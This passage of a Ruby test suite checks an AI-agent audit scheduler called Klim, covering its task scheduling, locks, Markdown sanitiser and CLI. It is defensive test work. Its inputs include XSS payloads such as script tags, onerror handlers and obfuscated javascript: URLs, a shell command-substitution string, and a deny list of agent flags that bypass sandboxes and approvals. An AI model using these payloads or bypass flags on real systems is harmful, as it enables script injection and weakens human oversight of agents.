    assert_includes File.read(launcher), "chains run nightly"

    long_dir = File.join(@data_dir, "d" * 250)
    @config.stub(:data_dir, long_dir) do
      err = assert_raises(AuditManager::ValidationError) do
        scheduler.build_schtasks_create_args({ "id" => "too-long", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      end
      assert_includes err.message, "261"
      refute_path_exists File.join(long_dir, "launchers", "klim-job-too-long.cmd")
    end

    @config.stub(:data_dir, "C:\\data\\100%") do
      err = assert_raises(AuditManager::ValidationError) do
        scheduler.build_schtasks_create_args({ "id" => "pct", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      end
      assert_includes err.message, "percent"
    end
  end

  def test_windows_task_slugs_namespace_jobs_and_chains
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    job_args = scheduler.build_schtasks_create_args({ "id" => "chain-foo", "cron_expr" => "0 2 * * *" }, :job)
    chain_args = scheduler.build_schtasks_create_args({ "id" => "foo", "cron_expr" => "0 2 * * *" }, :chain)
    job_name = job_args[job_args.index("/TN") + 1]
    chain_name = chain_args[chain_args.index("/TN") + 1]
    assert_equal "\\Klim\\klim-job-chain-foo", job_name
    assert_equal "\\Klim\\klim-chain-foo", chain_name
    refute_equal job_name, chain_name
    [job_name, chain_name].each do |name|
      slug = name.delete_prefix("\\Klim\\")
      assert_match(/\A[a-zA-Z0-9][a-zA-Z0-9_-]{0,100}\z/, slug)
      assert_operator slug.length, :<=, 75
    end
  end

  def test_windows_missing_folder_is_idempotent_and_real_errors_surface
    status = Struct.new(:success?)
    missing = "ERROR: The system cannot find the path specified.\r\n"
    denied = "ERROR: Access is denied.\r\n"
    capture = lambda do |*args, **_kwargs|
      if args.first == "schtasks" && args[1] == "/Query" && args[3] == "\\Klim\\"
        ["", missing, status.new(false)]
      else
        ["", "", status.new(true)]
      end
    end

    Open3.stub(:capture3, capture) do
      scheduler = AuditManager::Scheduler.new(@config, os: :windows)
      assert scheduler.remove![:ok], "missing folder must be idempotent on remove"
      assert_equal 0, scheduler.remove![:exit_code]
      assert scheduler.status[:ok]
      assert_equal "", scheduler.status[:content]
      assert scheduler.install![:ok]
    end

    capture_denied = ->(*_args, **_kwargs) { ["", denied, status.new(false)] }
    Open3.stub(:capture3, capture_denied) do
      scheduler = AuditManager::Scheduler.new(@config, os: :windows)
      remove = scheduler.remove!
      refute remove[:ok]
      assert_includes remove[:stderr], "Access is denied"
      refute scheduler.status[:ok]
      assert_includes scheduler.status[:error], "Access is denied"
      refute scheduler.install![:ok]
    end
  end

  def test_windows_remove_cleans_up_legacy_named_tasks_and_launchers
    status = Struct.new(:success?).new(true)
    launcher_dir = File.join(@config.data_dir, "launchers")
    FileUtils.mkdir_p(launcher_dir)
    legacy = File.join(launcher_dir, "chain-legacy.cmd")
    File.write(legacy, "@echo off\r\n")
    deletes = []
    capture = lambda do |*args, **_kwargs|
      if args[1] == "/Query"
        ["\"\\Klim\\chain-legacy\",\"Audit\",\"Ready\"\n", "", status]
      elsif args[1] == "/Delete"
        deletes << args[args.index("/TN") + 1]
        ["", "", status]
      else
        ["", "", status]
      end
    end

    Open3.stub(:capture3, capture) do
      assert AuditManager::Scheduler.new(@config, os: :windows).remove![:ok]
    end
    assert_equal ["\\Klim\\chain-legacy"], deletes
    refute_path_exists legacy
  end

  def test_windows_rejects_step_cron_expressions
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ["*/1 * * * *", "*/7 * * * *", "*/15 * * * *", "*/40 * * * *", "*/59 * * * *", "* */2 * * *"].each do |expr|
      reason = scheduler.cron_limitation(expr, :windows)
      refute_nil reason, "expected #{expr.inspect} to be rejected"
      assert_includes reason, "*/N"
      refute scheduler.cron_natively_supported?(expr, :windows)
    end

    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "step-job", "name" => "Step", "enabled" => true,
                                                    "cron_expr" => "*/15 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))
    status = Struct.new(:success?).new(true)
    commands = []
    capture = lambda do |*args, **_kwargs|
      commands << args
      ["", "", status]
    end
    Open3.stub(:capture3, capture) do
      result = AuditManager::Scheduler.new(@config, os: :windows).install!
      refute result[:ok]
      assert_includes result[:stderr], "*/N"
      refute commands.any? { |args| args.include?("/Create") }, "must not create a mis-scheduled task"
    end
    preview = AuditManager::Scheduler.new(@config, os: :windows).preview
    refute preview[:ok]
    assert_includes preview[:stderr], "*/N"
  end

  def test_windows_install_remove_and_status_hold_mutation_lock
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    lock_path = scheduler.send(:scheduler_mutation_lock_path)
    status = Struct.new(:success?).new(true)
    observed = []
    lock_held = lambda do
      File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |file|
        !file.flock(File::LOCK_EX | File::LOCK_NB)
      end
    end
    capture = lambda do |*args, **_kwargs|
      if args.first == "schtasks"
        observed << [args[1], lock_held.call]
        out = args[1] == "/Query" ? "\"\\Klim\\klim-job-legacy\",\"Audit\",\"Ready\"\n" : ""
        [out, "", status]
      else
        ["", "", status]
      end
    end

    Open3.stub(:capture3, capture) do
      assert scheduler.install![:ok]
      assert scheduler.remove![:ok]
      assert scheduler.status[:ok]
    end
    assert(observed.any? { |op, held| op == "/Create" && held })
    assert(observed.any? { |op, held| op == "/Delete" && held })
    assert(observed.any? { |op, held| op == "/Query" && held })
    assert_path_exists lock_path
  end

  def test_windows_concurrent_installs_serialize_updates
    tasks = {}
    tasks_mutex = Mutex.new
    status = Struct.new(:success?).new(true)
    a_creating = Queue.new
    gate = Queue.new
    capture = lambda do |*args, **_kwargs|
      case args[1]
      when "/Create"
        name = args[args.index("/TN") + 1]
        if name == "\\Klim\\klim-job-job-a"
          a_creating << :creating
          gate.pop
        end
        tasks_mutex.synchronize { tasks[name] = true }
        ["", "", status]
      when "/Query"
        lines = tasks_mutex.synchronize { tasks.keys.map { |task_name| "\"#{task_name}\",Audit,Ready" } }
        ["#{lines.join("\n")}\n", "", status]
      when "/Delete"
        name = args[args.index("/TN") + 1]
        tasks_mutex.synchronize { tasks.delete(name) }
        ["", "", status]
      else
        ["", "", status]
      end
    end

    scheduler_a = AuditManager::Scheduler.new(@config, os: :windows)
    scheduler_b = AuditManager::Scheduler.new(@config, os: :windows)
    item_a = { "id" => "job-a", "cron_expr" => "0 1 * * *" }
    item_b = { "id" => "job-b", "cron_expr" => "0 2 * * *" }
    Open3.stub(:capture3, capture) do
      scheduler_a.stub(:scheduled_items, [[item_a, :job]]) do
        scheduler_b.stub(:scheduled_items, [[item_b, :job]]) do
          thread_a = Thread.new { scheduler_a.install! }
          a_creating.pop
          thread_b = Thread.new { scheduler_b.install! }
          sleep 0.1
          refute tasks.key?("\\Klim\\klim-job-job-b"), "B must wait for A's mutation lock"
          gate << :go
          Timeout.timeout(5) { [thread_a, thread_b].each(&:join) }
        end
      end
    end
    assert_equal ["\\Klim\\klim-job-job-b"], tasks.keys
  end

  def test_macos_install_and_remove_hold_mutation_lock_and_write_plists_atomically
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    lock_path = scheduler.send(:scheduler_mutation_lock_path)
    agents_dir = File.join(@tmp_dir, "launch-agents-locked")
    plist = File.join(agents_dir, "io.klim.sample-local-audit.plist")
    status = Struct.new(:success?).new(true)
    observed = []
    writes = []
    lock_held = lambda do
      File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |file|
        !file.flock(File::LOCK_EX | File::LOCK_NB)
      end
    end
    capture = lambda do |*args, **_kwargs|
      observed << [args.first, lock_held.call] if args.first == "launchctl"
      ["", "", status]
    end
    original_write = AuditManager::AtomicFile.method(:write_text)
    write_spy = lambda do |path, content, **kwargs|
      writes << path
      original_write.call(path, content, **kwargs)
    end

    scheduler.stub(:launch_agents_dir, agents_dir) do
      Open3.stub(:capture3, capture) do
        AuditManager::AtomicFile.stub(:write_text, write_spy) do
          assert scheduler.install![:ok]
          assert_path_exists plist
          assert_includes File.read(plist), "io.klim.sample-local-audit"
          assert scheduler.remove![:ok]
        end
      end
    end
    assert_equal [plist], writes
    assert_equal 3, observed.size
    assert observed.all? { |_cmd, held| held }, "launchctl calls must run under the mutation lock"
    assert_path_exists lock_path
  end

  def test_linux_crontab_lock_is_stable_across_data_dirs
    other_config = AuditManager::Config.new(data_dir: File.join(@tmp_dir, "other-data"))
    path_a = AuditManager::Scheduler.new(@config, os: :linux).send(:linux_crontab_lock_path)
    path_b = AuditManager::Scheduler.new(other_config, os: :linux).send(:linux_crontab_lock_path)
    assert_equal path_a, path_b
    refute_includes path_a, @config.locks_dir
    assert_equal File.join(AuditManager::Platform.resolve_home.to_s, ".klim-linux-crontab.lock"), path_a
  end

  def test_scheduler_mutation_lock_is_stable_across_data_dirs
    other_config = AuditManager::Config.new(data_dir: File.join(@tmp_dir, "other-data"))
    %i[macos windows].each do |platform|
      path_a = AuditManager::Scheduler.new(@config, os: platform).send(:scheduler_mutation_lock_path)
      path_b = AuditManager::Scheduler.new(other_config, os: platform).send(:scheduler_mutation_lock_path)
      assert_equal path_a, path_b
      refute_includes path_a, @config.locks_dir
      assert_equal File.join(AuditManager::Platform.resolve_home.to_s, ".klim-#{platform}-scheduler.lock"), path_a
    end

    AuditManager::Platform.stub(:resolve_home, "") do
      err = assert_raises(AuditManager::ValidationError) do
        AuditManager::Scheduler.new(@config, os: :windows).send(:scheduler_mutation_lock_path)
      end
      assert_includes err.message, "HOME is not set"
    end
  end

  def test_windows_install_isolates_validation_error_and_continues_convergence
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    bad_item = { "id" => "bad-job", "cron_expr" => "0 1 * * *" }
    good_item = { "id" => "good-job", "cron_expr" => "0 2 * * *" }
    status = Struct.new(:success?).new(true)
    commands = []
    capture = lambda do |*args, **_kwargs|
      commands << args
      out = if args[1] == "/Query"
              "\"\\Klim\\klim-job-bad-job\",\"Audit\",\"Ready\"\n\"\\Klim\\klim-job-stale\",\"Audit\",\"Ready\"\n"
            else
              ""
            end
      [out, "", status]
    end
    original_builder = scheduler.method(:build_schtasks_create_args)
    build_stub = lambda do |item, kind, **kwargs|
      raise AuditManager::ValidationError, "Windows Task Scheduler /TR exceeds 261 characters for job 'bad-job'" if item["id"] == "bad-job"

      original_builder.call(item, kind, **kwargs)
    end

    result = nil
    Open3.stub(:capture3, capture) do
      scheduler.stub(:scheduled_items, [[bad_item, :job], [good_item, :job]]) do
        scheduler.stub(:build_schtasks_create_args, build_stub) do
          result = scheduler.install!
        end
      end
    end

    refute result[:ok]
    assert_includes result[:stderr], "exceeds 261 characters"
    created = commands.select { |args| args[1] == "/Create" }.map { |args| args[args.index("/TN") + 1] }
    deleted = commands.select { |args| args[1] == "/Delete" }.map { |args| args[args.index("/TN") + 1] }
    assert_equal ["\\Klim\\klim-job-good-job"], created
    assert_includes deleted, "\\Klim\\klim-job-bad-job"
    assert_includes deleted, "\\Klim\\klim-job-stale"
  end

  def test_cron_env_value_preserves_percent_and_rejects_control_chars
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    pct_dir = File.join(@tmp_dir, "100%dir")
    @config.stub(:data_dir, pct_dir) do
      create_sample_job("sample-local-audit")
      block = scheduler.preview[:stdout]
      assert_includes block.lines, "KLIM_DATA_DIR=#{pct_dir}\n"
      refute_includes block, "100\\%dir\""
      assert_includes block, "100\\%dir/logs/cron.log"
    end
    err = assert_raises(AuditManager::ValidationError) { scheduler.send(:cron_env_value, "bad\nvalue") }
    assert_includes err.message, "control characters"
  end

  def test_platform_blank_home_does_not_resolve_to_root
    env = { "HOME" => "", "USERPROFILE" => "/home/u" }
    assert_equal "/home/u", AuditManager::Platform.resolve_home(env)
    # Pass explicit host_os so the expected path does not depend on the host
    # running the suite.
    assert_equal "/home/u/.local/share/klim",
                 AuditManager::Platform.default_data_dir(env: env, host_os: "linux-gnu")
    assert_equal "/home/u/Library/Application Support/klim",
                 AuditManager::Platform.default_data_dir(env: env, host_os: "darwin23")
    assert_equal "/home/u/AppData/Local/klim",
                 AuditManager::Platform.default_data_dir(env: env, host_os: "mswin64")
    refute_nil AuditManager::Platform.resolve_home({ "HOME" => "   ", "USERPROFILE" => "/home/u" })
  end

  def test_markdown_renderer_neutralizes_raw_html_ial_and_obfuscated_urls
    r = AuditManager::MarkdownRenderer
    raw = r.render("{::nomarkdown}<script>alert(1)</script>{:/nomarkdown}")
    assert_includes raw, "&lt;script&gt;"
    refute_includes raw, "<script>"

    comment = r.render("<!--><script>alert(1)</script>-->")
    refute_includes comment, "<script>"

    meta = r.render("<meta http-equiv=\"refresh\" content=\"0;url=//evil\">")
    refute_includes meta, "http-equiv"
    refute_includes meta, "<meta"

    ial = r.render("[x](foo){: onclick=\"alert(1)\"}")
    assert_includes ial, "<a href=\"foo\">x</a>"
    refute_includes ial, "onclick"

    ["javascript:", "&#106;avascript:", "java\tscript:", "java\nscript:", "vbscript:", "data:"].each do |scheme|
      out = r.render("[x](#{scheme}alert(1))")
      assert_includes out, "href=\"#\"", "scheme #{scheme.inspect} bypassed: #{out}"
    end
    assert_includes r.render("![i](data:text/html,x)"), "src=\"#\""

    # Named HTML5 entities can hide the scheme separator or whitespace.
    ["javascript&colon;alert(1)", "&#106;avascript&colon;alert(1)"].each do |url|
      out = r.render("[x](#{url})")
      assert_includes out, "href=\"#\"", "named-entity url #{url.inspect} bypassed: #{out}"
    end
    img = r.render("![i](data&colon;image/svg+xml,x)")
    assert_includes img, "src=\"#\""
    refute_includes img, "data&colon;"
    assert_includes r.render("[ok](https://example.test/safe)"), "href=\"https://example.test/safe\""

    # Inner text survives unwrapping and legitimate URLs still render.
    assert_includes r.render("<b>bold</b> and <i>italic</i>"), "bold and italic"
    assert_includes r.render("[ok](https://example.test/a?b=1)"), "href=\"https://example.test/a?b=1\""
    assert_includes r.render("[mail](mailto:a@b.test)"), "href=\"mailto:a@b.test\""
    assert_includes r.render("- [x] done"), "checked=\"checked\""
  end

  def test_markdown_renderer_escapes_unsafe_abbreviation_values
    r = AuditManager::MarkdownRenderer
    out = r.render("*[<img src=x onerror=alert(1)>]: t\n\n[<img src=x onerror=alert(1)>]\n")
    assert_includes out, "&lt;img src=x onerror=alert(1)&gt;"
    refute_includes out, "<img"
    refute_includes out, "<abbr"

    svg_abbr = r.render("*[<svg/onload=alert(1)>]: t\n\n[<svg/onload=alert(1)>]\n")
    assert_includes svg_abbr, "&lt;svg/onload=alert(1)&gt;"
    refute_includes svg_abbr, "<svg"

    # Safe abbreviations and escaped titles keep their semantic markup.
    safe = r.render("ABBR\n\n*[ABBR]: <script>alert(1)</script>\n{: onclick=\"alert(1)\"\n}\n")
    assert_includes safe, "<abbr title=\"&lt;script&gt;alert(1)&lt;/script&gt;\">ABBR</abbr>"
    refute_includes safe, "onclick"
  end

  def test_markdown_renderer_escapes_math_with_ial_attributes
    r = AuditManager::MarkdownRenderer
    inline = r.render("a $$<script>alert(1)</script>$${: .x} b")
    assert_includes inline, "\\(&lt;script&gt;alert(1)&lt;/script&gt;\\)"
    refute_includes inline, "<script>"
    refute_includes inline, "<span"

    block = r.render("$$<script>alert(1)</script>$${: .x}\n")
    assert_includes block, "\\[&lt;script&gt;alert(1)&lt;/script&gt;\\]"
    refute_includes block, "<script>"
    refute_includes block, "<div"
  end

  def test_markdown_renderer_forbids_inline_options
    r = AuditManager::MarkdownRenderer
    bogus_engine = r.render("{::options math_engine=\"bogus\" /}\n\n$$<script>alert(1)</script>$$\n")
    assert_includes bogus_engine, "\\[&lt;script&gt;alert(1)&lt;/script&gt;\\]"
    refute_includes bogus_engine, "<script>"

    prefix = r.render("{::options footnote_prefix=\"<img src=x onerror=alert(1)>\" /}\n\nx[^1]\n\n[^1]: y\n")
    assert_includes prefix, "id=\"fnref:1\""
    refute_includes prefix, "<img"
    refute_includes prefix, "onerror"

    link_text = r.render("{::options footnote_link_text=\"<script>alert(1)</script>\" /}\n\nx[^1]\n\n[^1]: y\n")
    refute_includes link_text, "<script>"
    assert_includes link_text, ">1</a>"

    auto_id = r.render("{::options auto_id_prefix=\"<img src=x onerror=alert(1)>\" /}\n\n# Heading\n")
    assert_includes auto_id, "id=\"heading\""
    refute_includes auto_id, "<img"
  end

  def test_markdown_renderer_checks_blockquote_cite_url
    r = AuditManager::MarkdownRenderer
    ["javascript:alert(1)", "javascript&colon;alert(1)", "data:text/html,x"].each do |url|
      out = r.render("> q\n{: cite=\"#{url}\"}\n")
      assert_includes out, "<blockquote cite=\"#\">", "cite #{url.inspect} bypassed: #{out}"
      refute_includes out, url
    end
    assert_includes r.render("> q\n{: cite=\"https://example.test\"}\n"),
                    "<blockquote cite=\"https://example.test\">"
  end

  def test_markdown_renderer_preserves_safe_ial_refs_while_stripping_attrs
    r = AuditManager::MarkdownRenderer
    toc = r.render("* TOC\n{:toc onclick=\"alert(1)\" cite=\"javascript:alert(1)\"}\n\n# Heading\n\n## Sub\n")
    assert_includes toc, "id=\"markdown-toc\""
    assert_includes toc, "href=\"#heading\""
    assert_includes toc, "href=\"#sub\""
    refute_includes toc, "onclick"
    refute_includes toc, "javascript:"

    footnotes = r.render("x[^1]\n\n* Footnotes\n{:footnotes}\n\n[^1]: y\n")
    assert_includes footnotes, "<div class=\"footnotes\""
    refute_includes footnotes, "Footnotes"
  end

  def test_markdown_renderer_handles_deep_nesting_gracefully
    r = AuditManager::MarkdownRenderer
    deep = r.render(("- " * 300) + "x")
    assert_includes deep, "<pre>"
    assert_includes deep, "x</pre>"

    deep_html = r.render(("- " * 300) + "<script>alert(1)</script>")
    assert_includes deep_html, "&lt;script&gt;alert(1)&lt;/script&gt;"
    refute_includes deep_html, "<script>"
  end

  def test_api_jobs_requires_workspace_consent_and_validates_payload_shape
    post "/api/jobs", JSON.generate([]), "CONTENT_TYPE" => "application/json"
    assert_equal 400, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]

    post "/api/jobs", JSON.generate({ "jobs" => [1, "x"] }), "CONTENT_TYPE" => "application/json"
    assert_equal 422, last_response.status
    body = JSON.parse(last_response.body)
    assert_empty body["created"]
    assert_equal 2, body["errors"].size

    payload = {
      "jobs" => [{
        "id" => "api-autonomous", "name" => "API Autonomous", "repo_dir" => @repo_dir,
        "workspace_mode" => "worktree_autonomous", "source_type" => "prompt",
        "audit_prompt" => "do work", "agent_type" => "agy"
      }]
    }
    post "/api/jobs", JSON.generate(payload), "CONTENT_TYPE" => "application/json"
    assert_equal 422, last_response.status
    assert_includes JSON.parse(last_response.body)["errors"].first, "confirm_workspace_mode"
    assert_nil AuditManager::JobStore.new(@config).find("api-autonomous")

    post "/api/jobs", JSON.generate(payload.merge("confirm_workspace_mode" => "1")), "CONTENT_TYPE" => "application/json"
    assert_equal 201, last_response.status
    assert_equal "worktree_autonomous", AuditManager::JobStore.new(@config).find("api-autonomous")["workspace_mode"]
  end

  def test_draft_endpoints_reject_non_object_payloads_and_dangerous_agent_args
    post "/api/jobs/draft", JSON.generate([]), "CONTENT_TYPE" => "application/json"
    assert_equal 400, last_response.status
    assert_includes JSON.parse(last_response.body)["error"], "JSON object"

    assert_raises(AuditManager::ValidationError) do
      AuditManager::AgentDrafter.validate_draft_agent_args!("--dangerously-bypass-approvals-and-sandbox -C /etc")
    end
    assert_raises(AuditManager::ValidationError) do
      AuditManager::AgentDrafter.validate_draft_agent_args!("--dangerously-skip-permissions")
    end
    assert_raises(AuditManager::ValidationError) do
      AuditManager::AgentDrafter.validate_draft_agent_args!("--permission-mode=acceptEdits")
    end
    AuditManager::AgentDrafter.validate_draft_agent_args!("--model gpt-5")

    post "/api/jobs", JSON.generate({ "jobs" => [{
                                      "id" => "api-dangerous-args", "name" => "Danger", "repo_dir" => @repo_dir,
                                      "source_type" => "prompt", "audit_prompt" => "x", "agent_type" => "agy",
                                      "agent_args" => "--dangerously-skip-permissions"
                                    }] }), "CONTENT_TYPE" => "application/json"
    assert_equal 422, last_response.status
    assert_includes JSON.parse(last_response.body)["errors"].first, "sandbox/approval"
  end

  def test_validate_draft_agent_args_rejects_prefix_and_attached_short_forms
    ["--dangerously-bypass-hook-trust", "-sdanger-full-access", "-C/etc"].each do |args|
      assert_raises(AuditManager::ValidationError, "expected rejection of #{args}") do
        AuditManager::AgentDrafter.validate_draft_agent_args!(args)
      end
    end
    AuditManager::AgentDrafter.validate_draft_agent_args!("--model m1")
  end

  def test_validate_draft_agent_args_rejects_flags_embedded_in_combined_short_tokens
    ["-vC/tmp/evil", "-vsdanger", "-vy", "-yvC/tmp/evil"].each do |args|
      assert_raises(AuditManager::ValidationError, "expected rejection of #{args}") do
        AuditManager::AgentDrafter.validate_draft_agent_args!(args)
      end
    end
    AuditManager::AgentDrafter.validate_draft_agent_args!("--model m1")
  end

  def test_validate_draft_agent_args_allows_attached_alphabetic_short_values
    ["-mopus", "-mYes", "-mfast", "-tfast", "--model m1"].each do |args|
      assert_silent { AuditManager::AgentDrafter.validate_draft_agent_args!(args) }
    end
  end

  def test_validate_draft_agent_args_rejects_cd_directory_override
    ["--cd /tmp/evil", "--cd=/tmp/evil"].each do |args|
      err = assert_raises(AuditManager::ValidationError, "expected rejection of #{args}") do
        AuditManager::AgentDrafter.validate_draft_agent_args!(args)
      end
      assert_includes err.message, "directory override flag"
    end
  end

  def test_agent_drafter_treats_nonzero_exit_as_failure_even_with_stdout
    drafter = AuditManager::AgentDrafter.new(config: @config)
    def drafter.execute_readonly(**)
      ["{\"wrong\":true}", "not logged in", 1, false]
    end

    AuditManager::AgentRegistry.stub(:resolve_binary, "/fake/agy") do
      result = drafter.request_json(prompt: "draft", agent_type: "agy")
      assert_equal false, result[:ok]
      assert_includes result[:error], "exited with code 1"
    end
  end

  def test_dry_run_script_escapes_shell_metacharacters
    ENV["AUDIT_DRY_RUN"] = "1"
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    draft = drafter.draft_script(intent: 'audit $(touch MARKER) `touch MARKER2` "quote"')
    script = draft.dig("draft", "content")
    assert_includes script, "MARKER"
    if AuditManager::Platform.windows?
      assert_includes script, "$Intent = 'audit $(touch MARKER) `touch MARKER2` \"quote\"'"
      assert_includes script, 'Write-Output "- Intent: $Intent"'
    else
      intent_line = script.lines.grep(/Intent:/).first
      assert_includes intent_line, '\$'
      assert_includes intent_line, '\`'
      refute_match(/Intent: [^\\]*\$\(touch/, script)
    end
  end

  def test_array_query_params_do_not_crash_dashboard_and_reports
    get "/?page[]=1"
    assert_equal 200, last_response.status

    get "/reports?file[]=x"
    assert_equal 403, last_response.status
  end

  def test_spawn_env_clears_inherited_dry_run_for_normal_runs
    app = Object.new
    app.extend(AuditManager::Web::Helpers)
    def app.settings = Struct.new(:root).new("/tmp")
    def app.config = @config ||= AuditManager::Config.new(data_dir: ENV["KLIM_DATA_DIR"])

    ENV["AUDIT_DRY_RUN"] = "1"
    orig_rubyopt = ENV["RUBYOPT"]
    orig_bundler_orig = ENV["BUNDLER_ORIG_RUBYOPT"]
    begin
      ENV["RUBYOPT"] = "-rbundler/setup"
      ENV["BUNDLER_ORIG_RUBYOPT"] = "BUNDLER_ENVIRONMENT_PRESERVER_INTENTIONALLY_NIL"
      normal = app.build_spawn_env(dry_run: false)
      assert_equal true, normal.key?("AUDIT_DRY_RUN")
      assert_nil normal["AUDIT_DRY_RUN"]
      assert_equal "1", app.build_spawn_env(dry_run: true)["AUDIT_DRY_RUN"]
      AuditManager::ProcessRunner::UNSET_ENV_KEYS.each do |key|
        assert_equal true, normal.key?(key), "expected build_spawn_env to unset #{key}"
        assert_nil normal[key], "expected build_spawn_env[#{key}] to be nil"
      end
      assert_equal true, normal.key?("RUBYOPT")
      assert_nil normal["RUBYOPT"]
    ensure
      ENV["RUBYOPT"] = orig_rubyopt
      ENV["BUNDLER_ORIG_RUBYOPT"] = orig_bundler_orig
    end
  end

  def test_repo_inspect_rejects_arbitrary_existing_paths
    arbitrary = File.join(@tmp_dir, "arbitrary-dir")
    FileUtils.mkdir_p(arbitrary)
    post "/api/repo-inspect", { "path" => arbitrary }
    assert_equal 403, last_response.status
  end

  def test_repo_inspect_rejects_git_repo_outside_allowed_roots
    outside = File.join(@tmp_dir, "outside-repo")
    FileUtils.mkdir_p(outside)
    init_temp_git_repo(outside)

    post "/api/repo-inspect", { "path" => outside }
    assert_equal 403, last_response.status
  end

  def test_browser_strings_are_localized_from_locale_files_without_inline_scripts
    get "/"
    assert_equal 200, last_response.status
    raw = last_response.body
    match = raw.match(/data-i18n="([^"]+)"/)
    refute_nil match, "expected locale bridge on <html>"
    strings = JSON.parse(CGI.unescapeHTML(match[1]))
    assert_equal "Pause", strings.dig("en", "poll_pause")
    assert_equal "Duraklat", strings.dig("tr", "poll_pause")
    assert_equal "Worktree write", strings.dig("en", "suggested_mode_worktree_write")
    assert_equal "Worktree yazma", strings.dig("tr", "suggested_mode_worktree_write")
    assert_includes strings.dig("en", "suggested_mode_hint_worktree_write"), "never pushes"
    assert_includes strings.dig("tr", "suggested_mode_hint_worktree_autonomous"), "PR"
    refute_match(/<script(?![^>]*\bsrc\s*=)/i, raw)

    get "/?lang=tr"
    tr_match = last_response.body.match(/data-i18n="([^"]+)"/)
    refute_nil tr_match
    tr_strings = JSON.parse(CGI.unescapeHTML(tr_match[1]))
    assert_equal "Duraklat", tr_strings.dig("tr", "poll_pause")
    assert_equal "Dil", tr_strings.dig("tr", "language")
  end

  def test_i18n_interpolation_keeps_backslashes_and_cross_variable_values
    AuditManager::I18n.with_locale("en") do
      result = AuditManager::I18n.t("ui.jobs.notice_created", name: "Fix a\\1b & %{state}")
      assert_includes result, "Fix a\\1b"
      # A variable's value is not re-scanned as another placeholder.
      assert_includes result, "%{state}"
    end
    assert_equal "Job created: Fix a\\&b",
                 AuditManager::I18n.t("ui.jobs.notice_created", locale: "en", name: "Fix a\\&b")
  end

  def test_cli_reports_missing_inline_and_prompt_files_cleanly
    code, _out, err = run_cli(["jobs", "create", "--id", "missing-file", "--name", "Missing",
                               "--repo", @repo_dir, "--source", "inline",
                               "--inline-file", "/nonexistent/klim-script.sh"])
    assert_equal 2, code
    assert_includes err, "Error:"
    assert_includes err, "Cannot read inline script"

    code, _out, err = run_cli(["prompts", "create", "--id", "missing-file", "--title", "Missing",
                               "--file", "/nonexistent/klim-prompt.txt"])
    assert_equal 2, code
    assert_includes err, "Error:"
    assert_includes err, "Cannot read prompt body"
  end

  def test_cli_history_limit_zero_clamps_to_one
    AuditManager::HistoryStore.new(@config).append({ "job_id" => "h1", "status" => "ok", "timestamp" => "t1" })
    AuditManager::HistoryStore.new(@config).append({ "job_id" => "h2", "status" => "ok", "timestamp" => "t2" })
    run_cli(["history", "--limit", "0"])
    code, out, _err = run_cli(["history", "--limit", "0", "--json"])
    assert_equal 0, code
    assert_equal 1, JSON.parse(out).size
  end

  def test_cli_ui_validates_host_and_port
    code, _out, err = run_cli(["ui", "--port", "abc"])
    assert_equal 2, code
    assert_includes err, "--port"

    code, _out, err = run_cli(["ui", "--port", "99999"])
    assert_equal 2, code
    assert_includes err, "65535"

    ["0", "-1", "65536"].each do |bad_port|
      code, _out, err = run_cli(["ui", "--port=#{bad_port}"])
      assert_equal 2, code
      assert_includes err, "65535"
      refute_includes err, "ArgumentError"
    end

    previous_port = ENV["KLIM_UI_PORT"]
    begin
      ENV["KLIM_UI_PORT"] = "garbage"
      code, _out, err = run_cli(["ui"])
      assert_equal 2, code
      assert_includes err, "65535"
    ensure
      previous_port.nil? ? ENV.delete("KLIM_UI_PORT") : ENV["KLIM_UI_PORT"] = previous_port
    end

    code, _out, err = run_cli(["ui", "--host", "bad host"])
    assert_equal 2, code
    assert_includes err, "--host"
  end

  def test_completion_scripts_match_cli_surface
    bash = AuditManager::Completions.generate("bash")
    assert_includes bash, "COMPREPLY"
    assert_includes bash, 'compgen -W "list show create delete enable disable run runs"'
    refute_includes bash, "CURRENT"
    refute_includes bash, "_describe"

    zsh = AuditManager::Completions.generate("zsh")
    refute_includes zsh, "COMP_CWORD"
    refute_includes zsh, "COMPREPLY"
    refute_includes zsh, "compgen"
    assert_includes zsh, "schedule:Manage user-level scheduler"
    assert_includes zsh, "--workspace"

    fish = AuditManager::Completions.generate("fish")
    %w[workspace bin model timeout report-dir].each { |flag| assert_includes fish, "-l #{flag}" }
    assert_includes fish, "__fish_seen_subcommand_from chains"

    # Every long option declared by the CLI must appear in every completion
    # script; otherwise tab completion drifts from the accepted surface.
    scripts = %w[bash zsh fish pwsh].to_h { |shell| [shell, AuditManager::Completions.generate(shell)] }
    declared_flags = %w[
      all dry-run json no-update-check check context-report id name repo agent bin model args source
      workspace script inline-file prompt prompt-id cron timeout report-dir disabled title description
      content file job status limit path host port steps handoff continue-on-error lang
    ]
    declared_flags.each do |flag|
      scripts.each do |shell, script|
        pattern = if shell == "fish"
                    /(?<![-\w])-l #{Regexp.escape(flag)}(?![-\w])/
                  else
                    /(?<![-\w])--#{Regexp.escape(flag)}(?![-\w])/
                  end
        assert_match pattern, script, "#{shell} completion is missing #{shell == "fish" ? "-l #{flag}" : "--#{flag}"}"
      end
    end

    # The `chain` alias and the version short flag are part of the surface too.
    scripts.each do |shell, script|
      assert_includes script, "chain", "#{shell} completion is missing the chain alias"
    end
    assert_includes scripts["bash"], "-c"
    assert_includes scripts["zsh"], "-c"
    assert_includes scripts["fish"], "-s c"
    assert_includes scripts["pwsh"], "-c"

    # Completion scanners and the CLI share one value-taking option list.
    assert_equal AuditManager::Completions::VALUE_TAKING_OPTIONS,
                 AuditManager::CLI::VALUE_TAKING_OPTIONS
    %w[bash zsh pwsh].each do |shell|
      AuditManager::Completions::COMPLETION_VALUE_OPTIONS.each do |option|
        assert_includes scripts[shell], option, "#{shell} completion scanner is missing #{option}"
      end
    end
  end

